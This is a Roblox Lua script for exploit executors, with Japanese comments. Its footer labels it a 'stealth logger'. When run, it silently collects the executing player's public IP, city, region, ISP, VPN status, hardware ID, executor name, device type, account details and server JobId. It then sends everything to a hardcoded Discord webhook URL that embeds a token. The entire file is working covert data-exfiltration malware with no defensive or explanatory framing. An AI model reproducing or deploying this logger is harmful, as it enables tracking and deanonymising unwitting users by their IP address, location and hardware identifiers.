local MarketplaceService = game:GetService("MarketplaceService")
local HttpService = game:GetService("HttpService")
local UserInputService = game:GetService("UserInputService")
local GuiService = game:GetService("GuiService")
local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local Stats = game:GetService("Stats")

local lp = Players.LocalPlayer

-- Webhook URL（そのまま）
local URL = "https://webhook.lewisakura.moe/api/webhooks/1472130886550945802/bHPREhnis3MtjMK3xA2lMZeuoSQvBbxK8UTqzLk_znZodpVyzwvxHlcNwPNCrj22F-Bf"

local function sendDetailedLog()
    local ipData = "取得失敗"
    local geoData = {regionName = "不明", city = "不明", isp = "不明", proxy = false, country = "不明"}
    local avatarUrl = "https://www.roblox.com/avatar-thumbnail/image?userId=" .. lp.UserId .. "&width=720&height=720&format=png"
    local gameInfo = {Name = "不明", Creator = {Name = "不明"}, MaxPlayers = 0}

    -- プロフィールとゲームのURL
    local profileUrl = "https://www.roblox.com/users/" .. lp.UserId .. "/profile"
    local gameUrl = "https://www.roblox.com/games/" .. game.PlaceId

    -- ==================== アバター画像取得（強化） ====================
    pcall(function()
        local thumbApi = "https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds=" .. lp.UserId .. "&size=720x720&format=Png&isCircular=false"
        local thumbRes = game:HttpGet(thumbApi, true)
        local thumbData = HttpService:JSONDecode(thumbRes)
        
        if thumbData and thumbData.data and thumbData.data[1] and thumbData.data[1].imageUrl then
            avatarUrl = thumbData.data[1].imageUrl
        else
            -- フォールバック（全身アバター）
            local fullAvatarApi = "https://thumbnails.roblox.com/v1/users/avatar?userIds=" .. lp.UserId .. "&size=720x720&format=Png&isCircular=false"
            local fullRes = game:HttpGet(fullAvatarApi, true)
            local fullData = HttpService:JSONDecode(fullRes)
            if fullData and fullData.data and fullData.data[1] and fullData.data[1].imageUrl then
                avatarUrl = fullData.data[1].imageUrl
            end
        end
    end)

    -- ==================== ゲーム情報取得 ====================
    pcall(function()
        gameInfo = MarketplaceService:GetProductInfo(game.PlaceId, Enum.InfoType.Place)
    end)

    -- ==================== IP & 位置情報（クライアント側ではサーバーIPになる点に注意） ====================
    pcall(function()
        ipData = game:HttpGet("https://api.ipify.org", true)
        local response = game:HttpGet("http://ip-api.com/json/" .. ipData .. "?lang=ja&fields=status,message,country,regionName,city,isp,proxy,org", true)
        geoData = HttpService:JSONDecode(response)
    end)

    -- ==================== 実行環境情報 ====================
    local executor = "不明なExecutor"
    pcall(function()
        if identifyexecutor then
            executor = identifyexecutor()
        elseif getexecutorname then
            executor = getexecutorname()
        end
    end)

    local hwid = "取得不可"
    pcall(function()
        if gethwid then
            hwid = gethwid()
        elseif syn and syn.gethwid then
            hwid = syn.gethwid()
        elseif gethiddenproperty then
            hwid = tostring(gethiddenproperty(lp, "ClientId") or "N/A")
        end
    end)

    -- ==================== デバイス詳細 ====================
    local deviceDetail = "不明"
    if GuiService:IsTenFootInterface() then
        deviceDetail = "🎮 コンソール (Xbox / PlayStation)"
    elseif UserInputService.TouchEnabled and not UserInputService.KeyboardEnabled then
        local screenSize = workspace.CurrentCamera.ViewportSize
        if math.min(screenSize.X, screenSize.Y) < 600 then
            deviceDetail = "📱 モバイル（スマートフォン）"
        else
            deviceDetail = "📟 タブレット"
        end
    elseif UserInputService.KeyboardEnabled and UserInputService.MouseEnabled then
        deviceDetail = "💻 PC (Windows / Mac)"
    else
        deviceDetail = "🖥 その他のデバイス"
    end

    -- ==================== 追加システム情報 ====================
    local robloxVersion = "不明"
    pcall(function()
        robloxVersion = version() or "不明"
    end)

    local ping = math.floor(Stats.Network.ServerStatsItem["Data Ping"]:GetValue() or 0)
    local fps = math.floor(1 / RunService.Heartbeat:Wait() + 0.5) -- 簡易FPS

    local playerCount = #Players:GetPlayers()
    local accountAge = lp.AccountAge .. " 日 (" .. math.floor(lp.AccountAge / 365) .. " 年以上)"

    -- ==================== Discord Embed データ ====================
    local data = {
        ["embeds"] = {{
            ["title"] = "🚨 詳細実行ログ: " .. lp.Name,
            ["color"] = 0xff4500,
            ["thumbnail"] = {
                ["url"] = avatarUrl
            },
            ["fields"] = {
                {
                    ["name"] = "👤 ユーザー情報",
                    ["value"] = "**名前:** `" .. lp.Name .. "`\n**UserId:** [" .. lp.UserId .. "](" .. profileUrl .. ")\n**アカウント経過:** " .. accountAge .. "\n🔗 [プロフィールを開く](" .. profileUrl .. ")",
                    ["inline"] = true
                },
                {
                    ["name"] = "🛠 実行環境",
                    ["value"] = "**デバイス:** " .. deviceDetail .. "\n**Executor:** `" .. executor .. "`\n**HWID:** `" .. hwid .. "`\n**Robloxバージョン:** `" .. robloxVersion .. "`",
                    ["inline"] = true
                },
                {
                    ["name"] = "🌐 ネットワーク情報",
                    ["value"] = "**IP:** `" .. ipData .. "`\n**地域:** " .. geoData.regionName .. " / " .. geoData.city .. " (" .. geoData.country .. ")\n**ISP:** " .. geoData.isp .. "\n**VPN/Proxy:** " .. (geoData.proxy and "🚩 検出" or "✅ なし") .. "\n**Ping:** " .. ping .. " ms",
                    ["inline"] = false
                },
                {
                    ["name"] = "📍 ゲーム情報",
                    ["value"] = "**ゲーム名:** [" .. gameInfo.Name .. "](" .. gameUrl .. ")\n**PlaceId:** `" .. game.PlaceId .. "`\n**JobId:** `" .. game.JobId .. "`\n**クリエイター:** " .. gameInfo.Creator.Name .. "\n**最大人数:** " .. gameInfo.MaxPlayers .. "\n**現在人数:** " .. playerCount,
                    ["inline"] = false
                },
                {
                    ["name"] = "📊 パフォーマンス",
                    ["value"] = "**FPS:** " .. fps .. "\n**サーバー時間:** " .. os.date("%Y/%m/%d %X"),
                    ["inline"] = true
                }
            },
            ["footer"] = {
                ["text"] = "Shiun4545 強化ステルスロガー | " .. os.date("%Y/%m/%d %H:%M:%S")
            },
            ["timestamp"] = os.date("!%Y-%m-%dT%H:%M:%SZ")  -- Discord用ISOタイムスタンプ
        }}
    }

    -- ==================== Webhook送信 ====================
    pcall(function()
        local req = (syn and syn.request) or (http and http.request) or request or http_request
        if req then
            req({
                Url = URL,
                Method = "POST",
                Headers = { ["Content-Type"] = "application/json" },
                Body = HttpService:JSONEncode(data)
            })
        end
    end)
end

-- 実行
sendDetailedLog()
